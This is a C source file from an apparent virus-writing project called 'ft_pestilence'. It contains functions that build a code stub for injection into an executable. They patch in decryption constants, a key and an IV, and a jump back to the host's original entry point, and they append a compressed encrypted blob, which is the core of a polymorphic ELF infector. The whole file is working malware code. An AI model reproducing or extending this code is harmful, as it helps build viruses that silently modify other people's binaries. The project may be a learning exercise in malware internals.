#include "ft_pestilence.h"

// Build the injected stub in its own buffer and patch it for this binary.
// Class-independent: the caller passes the assembled stub bytes (the 64-bit or
// the 32-bit stub) via `stub`/`stub_len`. The payload is just the stub.
// The only value unknown at assembly time is JMP_MKR, replaced here with the
// rel32 displacement of the return jump to the original entry point.
bool build_stub(t_pestilence *p, const unsigned char *stub, size_t stub_len)
{
    p->payload_size = stub_len;
    p->payload      = ft_calloc(1, p->payload_size);
    if(!p->payload)
    {
        return false;
    }

    // Copy the assembled stub.
    ft_memcpy(p->payload, stub, stub_len);

    // Locate the JMP_MKR placeholder (the jmp's rel32 displacement).
    size_t  disp_offset = 0;
    bool    found       = false;
    for(size_t k = 0; k + 4 <= stub_len; k++)
    {
        if(*(uint32_t *)(p->payload + k) == JMP_MKR)
        {
            disp_offset = k;
            found       = true;
            break;
        }
    }
    if(!found)
    {
        return false;
    }

    size_t  next_offset = disp_offset + 4;
    int64_t jmp_delta   = (int64_t)p->entry - (int64_t)(p->payload_va + next_offset);
    if(jmp_delta < INT32_MIN || jmp_delta > INT32_MAX)
    {
        return false;
    }
    *(int32_t *)(p->payload + disp_offset) = (int32_t)jmp_delta;

    return true;
}

// Overwrite every 4-byte occurrence of `marker` in [0, limit) with `value`.
static bool patch_all(unsigned char *buffer, size_t limit,
                      uint32_t marker, uint32_t value)
{
    bool found = false;
    for(size_t k = 0; k + 4 <= limit; k++)
    {
        if(*(uint32_t *)(buffer + k) == marker)
        {
            *(uint32_t *)(buffer + k) = value;
            found = true;
        }
    }
    return found;
}

static bool patch_16bytes(unsigned char *buffer, size_t limit,
                          uint32_t marker, const uint8_t src[16])
{
    bool found = false;
    for(size_t k = 0; k + 16 <= limit; k++)
    {
        bool match = true;
        for(int i = 0; i < 4; i++)
        {
            if(*(uint32_t *)(buffer + k + 4 * i) != marker)
            {
                match = false;
                break;
            }
        }
        if(match)
        {
            ft_memcpy(buffer + k, src, 16);
            found = true;
        }
    }
    return found;
}

// Build the injected stub in its own buffer and patch it for this binary.
// Class-independent: the caller passes the assembled stub bytes (the 64-bit or
// the 32-bit stub) via `stub`/`stub_len`. Layout: [stub][compressed blob].
// Values unknown at assembly time are marker placeholders overwritten here:
//   - the 4 decode constants via patch_all (delta = payload_va - seg_vaddr,
//     blob offset, compressed length, original length);
//   - JMP_MKR, replaced with the rel32 displacement of the return jump to the
//     original entry point.
// Marker searches stay within the stub bytes; the blob is never patched.
bool build_stub_poly(t_pestilence *p, const unsigned char *stub, size_t stub_len)
{
    p->payload_size = stub_len + p->blob_size;
    p->payload      = ft_calloc(1, p->payload_size);
    if(!p->payload)
    {
        return false;
    }

    // Copy the assembled stub, then append the compressed blob after it.
    ft_memcpy(p->payload, stub, stub_len);
    if(p->blob)
        ft_memcpy(p->payload + stub_len, p->blob, p->blob_size);

    // Locate the JMP_MKR placeholder (the jmp's rel32 displacement).
    size_t  disp_offset = 0;
    bool    found       = false;
    for(size_t k = 0; k + 4 <= stub_len; k++)
    {
        if(*(uint32_t *)(p->payload + k) == JMP_MKR)
        {
            disp_offset = k;
            found       = true;
            break;
        }
    }
    if(!found)
    {
        return false;
    }

    uint64_t delta = p->payload_va - p->seg_vaddr;
    if(     !patch_all(p->payload, stub_len, DELTA_MKR,         (uint32_t)delta)
        ||  !patch_all(p->payload, stub_len, STUB_CODE_LEN_MKR,      (uint32_t)stub_len)
        ||  !patch_all(p->payload, stub_len, BLOB_SIZE_MKR,     (uint32_t)p->blob_size)
        ||  !patch_all(p->payload, stub_len, ORIGIN_LEN_MKR,    (uint32_t)p->origin_len)
        ||  !patch_all(p->payload, stub_len, RLE_LEN_MKR,       (uint32_t)p->blob_size))
    {
        return false;
    }

    if(     !patch_16bytes(p->payload, stub_len, KEY_MKR, p->DK.key)
        ||  !patch_16bytes(p->payload, stub_len, IV_MKR,  p->DK.iv))
    {
        return false;
    }

    // Patch the rel32 back to the original entrypoint:
    // disp = entry - (address of the instruction following the jmp)
    size_t  next_offset = disp_offset + 4;
    int64_t jmp_delta   = (int64_t)p->entry - (int64_t)(p->payload_va + next_offset);
    if(jmp_delta < INT32_MIN || jmp_delta > INT32_MAX)
    {
        return false;
    }
    *(int32_t *)(p->payload + disp_offset) = (int32_t)jmp_delta;

    return true;
}

